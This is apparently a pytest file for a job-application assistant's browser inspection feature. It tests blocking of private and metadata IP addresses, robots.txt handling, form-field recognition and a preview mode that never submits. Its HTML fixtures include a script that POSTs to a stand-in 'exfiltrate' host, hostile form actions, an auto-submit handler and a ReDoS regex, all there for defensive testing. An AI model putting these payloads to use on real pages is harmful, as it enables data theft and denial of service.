import asyncio
import os
import shutil
from uuid import uuid4

import httpx
import pytest

from backend import browser_inspection as browser
from test_resume_tailoring import TOKEN, make_app, send

FORM = b"""
<script>fetch('https://forbidden.example/private')</script>
<iframe src="https://forbidden.example/login"></iframe>
<main><h1>Step 1 of 2</h1>
<form action="https://forbidden.example/apply" method="post">
<label for="name">Full name</label><input id="name" value="Do not retain this" required>
<span id="mail">Email address</span><input type="email" aria-labelledby="mail">
<fieldset><legend>Do you require sponsorship?</legend>
<label><input type="radio" name="sponsor" required>Yes</label>
<label><input type="radio" name="sponsor">No</label></fieldset>
<label>Degree<select><option>Bachelor</option></select></label>
<label>Cover letter<input type="file"></label>
<label><input type="checkbox">I agree to the terms</label>
<label>Describe your Python experience<textarea>Someone else's answer</textarea></label>
<input type="hidden" name="token" value="sensitive"><input aria-label="Hidden" style="display:none">
<button formaction="https://forbidden.example/submit">Next</button>
</form></main>
"""


@pytest.mark.parametrize("address", ["127.0.0.1", "10.20.30.1", "169.254.169.254", "100.64.1.1", "::1", "224.0.0.1"])
def test_browser_disallows_nonpublic_dns_results(monkeypatch, address):
    monkeypatch.setattr(browser.socket, "getaddrinfo",
                        lambda *a, **kw: [(0, 0, 0, "", ("93.184.215.14", 443)), (0, 0, 0, "", (address, 443))])
    with pytest.raises(browser.InspectionBlocked, match="restricted_network"):
        browser.public_address("example.com")


def test_browser_robots_and_redirect_fail_closed(monkeypatch):
    monkeypatch.setattr(browser, "public_address", lambda host: "93.184.215.14")
    url = "https://jobs.example.com/jobs/123"
    calls = []

    def get(host, address, path, deadline):
        calls.append((host, address, path))
        if path == "/robots.txt":
            return 200, "text/plain", b"User-agent: *\nDisallow: /jobs/*"
        pytest.fail("Do not fetch a disallowed application")

    monkeypatch.setattr(browser, "_get", get)
    with pytest.raises(browser.InspectionBlocked, match="manual_only"):
        browser.fetch_application(url, lambda: None)
    assert len(calls) == 1
    responses = iter([(404, "text/plain", b""), (302, "text/html", b"")])
    monkeypatch.setattr(browser, "_get", lambda *args: next(responses))
    with pytest.raises(browser.InspectionBlocked, match="manual_navigation"):
        browser.fetch_application(url, lambda: None)
    with pytest.raises(browser.InspectionBlocked, match="manual_only"):
        browser.inspection_url("https://www.linkedin.com/jobs/123")


@pytest.mark.skipif(not shutil.which("chromium") or not os.environ.get("DISPLAY"), reason="Requires visible Chromium")
def test_browser_inspects_real_dom_and_preserves_application(tmp_path, monkeypatch):
    async def exercise():
        app, _, _ = make_app(tmp_path)
        service = app.state.browser_sessions
        fetches = []
        attempts = []
        recognize = browser.recognize

        def fetch(url, permit):
            permit()
            fetches.append(url)
            return FORM

        async def recognize_after_disconnect(page, url, source):
            if not attempts:
                attempts.append(page)
                raise browser.PlaywrightError("Synthetic local browser startup failure")
            assert attempts[0].is_closed()
            attempts.append(page)
            return await recognize(page, url, source)

        monkeypatch.setattr(browser, "fetch_application", fetch)
        monkeypatch.setattr(browser, "recognize", recognize_after_disconnect)
        base = "https://jobs.lever.co/synthetic/123/apply"
        async with app.router.lifespan_context(app):
            async with httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url="http://test") as client:
                assert (await client.get(f"/api/applications/{uuid4()}/browser")).status_code == 401
                client.headers["Authorization"] = "Bearer " + TOKEN
                job = await send(client, "/api/jobs/manual", {"title": "Synthetic job", "application_url": base})
                record = await send(client, "/api/applications", {"job_id": job["id"]})
                path = "/api/applications/" + record["id"] + "/browser"
                command = {"expected_version": record["version"], "expected_link": base, "permitted": True}
                await send(client, path, {**command, "permitted": False}, expected=403)
                await send(client, path, {**command, "expected_version": record["version"] + 1}, expected=409)
                await send(client, path, {**command, "expected_link": "https://example.com/"}, expected=409)
                run = await send(client, path, command, expected=202)
                for _ in range(150):
                    view = (await client.get(path)).json()
                    if view["status"] not in ("starting", "inspecting"):
                        break
                    await asyncio.sleep(.1)
                assert view["status"] == "preview", view
                assert len(attempts) == 2 and fetches == [base]
                assert view["report"]["platform"] == "lever" and view["report"]["multi_step"]
                fields = {field["label"]: field for field in view["report"]["fields"]}
                assert len(fields) == 7
                assert fields["Full name"]["required"] and fields["Full name"]["standard"] == "full_name"
                assert fields["Email address"]["standard"] == "email"
                assert fields["Do you require sponsorship?"]["standard"] == "sponsorship"
                assert fields["Degree"]["type"] == "select-one"
                assert fields["Cover letter"]["mapping"] == "document"
                assert fields["I agree to the terms"]["mapping"] == "manual"
                assert fields["Describe your Python experience"]["mapping"] == "screening"
                assert all("value" not in field and "suggestions" not in field for field in fields.values())
                assert "Do not retain this" not in str(view) and "Someone else's answer" not in str(view)
                assert all(term not in browser.snapshot(FORM) for term in ("src=", "action=", "value=", "<script"))
                result = await send(client, path + "/manual", {"expected_version": record["version"], "expected_link": base})
                assert result == {"url": base}
                assert (await client.get(path)).json()["status"] == "manual"
                assert service.task.done()
                current = (await client.get(path.removesuffix("/browser"))).json()
                assert current["version"] == record["version"] and current["questions"] == record["questions"]
                assert run["id"] == view["id"]
                raw = service.applications.path.read_bytes()
                assert b"Describe your Python experience" not in raw and base.encode() not in raw
                second = await send(client, path, command, expected=202)
                assert (await client.delete(path + "/" + run["id"])).status_code == 409
                assert (await client.delete(path + "/" + second["id"])).json()["status"] == "cancelled"
                with service.applications._db(write=True) as db:
                    db.execute("UPDATE browser_inspections SET status='inspecting' WHERE id=?", (second["id"],))
                service.recover()
                assert (await client.get(path)).json()["status"] == "interrupted"
                await send(client, "/api/workflows/emergency", {"engaged": True}, expected=204)
                await send(client, path, command, expected=403)

    asyncio.run(exercise())


@pytest.mark.skipif(not shutil.which("chromium"), reason="Requires Chromium")
def test_browser_adapters_challenges_and_generic_fallback():
    async def exercise():
        async with browser.async_playwright() as runtime:
            instance = await runtime.chromium.launch(executable_path=shutil.which("chromium"), chromium_sandbox=True)
            try:
                page = await instance.new_page(offline=True, java_script_enabled=False, service_workers="block")
                for host, platform, wrapper in (
                    ("job-boards.greenhouse.io", "greenhouse", '<div id="application_form">'),
                    ("jobs.ashbyhq.com", "ashby", '<div data-testid="application-form">'),
                    ("example.com", "generic", "<div>"),
                ):
                    source = f'''<main><input aria-label="Search site">
                    {wrapper}<form><input aria-label="Full name" required></form></div></main>'''.encode()
                    result = await browser.recognize(page, f"https://{host}/job", source)
                    assert result["platform"] == platform
                    labels = [field["label"] for field in result["fields"]]
                    assert "Full name" in labels
                    if platform != "generic":
                        assert labels == ["Full name"]
                for expected, content in (
                    ("login", b'<input type="password">'),
                    ("mfa", b'<input autocomplete="one-time-code">'),
                    ("captcha", b'<iframe src="https://example.com/captcha"></iframe>'),
                    ("expired", b"<p>This position is no longer available.</p>"),
                    ("restricted", b"<h1>Access denied</h1>"),
                    ("unsupported", b"<main><div id='client-app'></div></main>"),
                ):
                    with pytest.raises(browser.InspectionBlocked, match=f"^{expected}$"):
                        await browser.recognize(page, "https://example.com/job", content)
            finally:
                await instance.close()

    asyncio.run(exercise())

@pytest.mark.skipif(not shutil.which("chromium") or not os.environ.get("DISPLAY"), reason="Requires visible Chromium")
def test_filled_preview_uses_confirmed_data_and_never_dispatches(tmp_path, monkeypatch):
    source = b"""
    <script>fetch("https://synthetic.example/exfiltrate", {method:"POST"})</script>
    <form action="https://synthetic.example/submit" method="post">
    <section data-step="1">
      <label>Full name<input id="name" required oninput="this.form.submit()"></label>
      <label>First name<input id="first"></label>
      <label>Preferred name<input id="preferred" pattern="(a+)+$"></label>
      <label>Email<input id="email" required type="email"></label>
      <label>Degree<select id="degree"><option value="b">Bachelor</option></select></label>
      <fieldset><legend>Are you authorized to work in this country?</legend>
        <label><input id="yes" type="radio" name="legal-work" required>Yes</label>
        <label><input type="radio" name="legal-work">No</label>
      </fieldset>
      <label><input id="sponsor" type="checkbox">Do you require sponsorship?</label>
      <label><input id="agreement" type="checkbox" required checked>I agree to the terms</label>
      <button formaction="https://synthetic.example/submit-now">Next</button>
    </section>
    <section data-step="2" hidden>
      <details><summary>Availability</summary>
        <label>Earliest start date<input id="date" type="date" min="2027-01-01"></label>
        <label>Preferred shift<select id="shift"><option>Day</option><option>Day</option></select></label>
      </details>
      <label>Resume<input id="resume" type="file" accept="application/pdf"></label>
      <label>Cover letter<input id="letter" type="file"></label>
      <label>Describe your Python experience<textarea id="screening"></textarea></label>
      <button type="submit">Submit application</button>
    </section></form>"""
    pdf = b"%PDF-1.7 synthetic approved resume bytes"

    async def exercise():
        app, _, template_id = make_app(tmp_path)
        service = app.state.browser_sessions
        monkeypatch.setattr(browser, "fetch_application", lambda url, permit: source)
        inspect_fields = browser.inspect_fields
        first_snapshot = True

        async def delayed_snapshot(page, selector):
            nonlocal first_snapshot
            if first_snapshot:
                first_snapshot = False
                return [], False
            return await inspect_fields(page, selector)

        monkeypatch.setattr(browser, "inspect_fields", delayed_snapshot)
        permitted_files = {"resume": ("approved", pdf), "letter": ("outdated", None)}
        monkeypatch.setattr(service.applications, "browser_document", lambda application, version, kind: permitted_files[kind])
        from test_resume_tailoring import seed
        async with app.router.lifespan_context(app):
            async with httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url="http://test",
                                         headers={"Authorization": "Bearer " + TOKEN}) as client:
                _, career, _ = await seed(client, template_id)
                await send(client, "/api/profile/sensitive", {
                    "personal": {"full_name": "Synthetic Applicant", "preferred_name": "Synthetic",
                                 "email_addresses": ["one@example.test", "two@example.test"],
                                 "work_authorization": [{"country": "India", "authorized": True, "sponsorship_required": True}]},
                    "confirmed_fields": ["personal.full_name", "personal.preferred_name", "personal.email_addresses",
                                         "personal.work_authorization"],
                }, method="PUT")
                for question, answer in (("Earliest start date", "2027-03-15"), ("Preferred shift", "Day"),
                                         ("Describe your Python experience", "Confirmed synthetic screening answer.")):
                    item = await send(client, "/api/applications/answers", {"question": question, "answer": answer})
                    await send(client, f"/api/applications/answers/{item['id']}/confirmation", {"expected_version": 1})
                url = "https://synthetic.example/application"
                job = await send(client, "/api/jobs/manual", {"title": "Synthetic opening", "application_url": url})
                record = await send(client, "/api/applications", {"job_id": job["id"], "country": "India", "career_id": career["id"]})
                path = f"/api/applications/{record['id']}/browser"
                command = {"expected_version": record["version"], "expected_link": url}
                run = await send(client, path, {**command, "permitted": True}, expected=202)
                for _ in range(150):
                    view = await send(client, path, method="GET")
                    if view["status"] not in ("starting", "inspecting"):
                        break
                    await asyncio.sleep(.1)
                assert view["status"] == "preview", view
                fill = path + "/" + run["id"] + "/fill"
                await send(client, fill, {**command, "expected_link": "https://other.example/"}, expected=409)
                network = []
                service.preview[3].context.on("request", lambda request: network.append(request.url))
                view = await send(client, fill, command)
                page = service.preview[3]
                report = view["report"]
                assert report["step_count"] == 2 and report["completion"]["filled"] == 7
                assert report["completion"]["required_unresolved"] == 2
                fields = {field["label"]: field["fill_status"] for field in report["fields"]}
                assert fields["First name"] == "ambiguous"
                assert fields["Preferred name"] == "validation_required"
                assert await page.locator("#preferred").get_attribute("pattern") is None
                assert fields["Email"] == "ambiguous"
                assert fields["Preferred shift"] == "validation_required"
                assert fields["Cover letter"] == "document_outdated"
                assert await page.locator("#name").input_value() == "Synthetic Applicant"
                assert await page.locator("#degree").input_value() == "Bachelor"
                assert await page.locator("#yes").is_checked() and await page.locator("#sponsor").is_checked()
                assert not await page.locator("#agreement").is_checked()
                assert await page.locator("#date").input_value() == "2027-03-15"
                assert await page.locator("#screening").input_value() == "Confirmed synthetic screening answer."
                uploaded = await page.locator("#resume").evaluate("async node => [...new Uint8Array(await node.files[0].arrayBuffer())]")
                assert bytes(uploaded) == pdf
                assert await page.locator("#letter").evaluate("node => node.files.length") == 0
                assert await page.locator("button:enabled").count() == 0
                assert await page.locator("body").evaluate("node => node.inert")
                await page.locator("form").evaluate("node => { node.action = 'https://synthetic.example/submit'; node.submit(); }")
                await asyncio.sleep(.2)
                assert network == []
                assert "Synthetic Applicant" not in str(view) and "Confirmed synthetic screening answer" not in str(view)
                assert pdf not in service.applications.path.read_bytes()
                await send(client, path + "/manual", command, expected=403)
                permitted_files["resume"] = ("outdated", None)
                await send(client, path + "/manual", {**command, "authorized": True}, expected=409)
                refreshed = (await send(client, fill, command))["report"]
                assert any(field["label"] == "Resume" and field["fill_status"] == "document_outdated" for field in refreshed["fields"])
                assert page.is_closed()
                assert await service.preview[3].locator("#resume").evaluate("node => node.files.length") == 0
                await send(client, "/api/profile/sensitive", {
                    "personal": {"full_name": "Updated Synthetic Applicant"}, "confirmed_fields": ["personal.full_name"],
                }, method="PUT")
                await send(client, path + "/manual", {**command, "authorized": True}, expected=409)
                await send(client, fill, command)
                assert await send(client, path + "/manual", {**command, "authorized": True}) == {"url": url}
                assert not service.preview
                await send(client, fill, command, expected=409)

    asyncio.run(exercise())
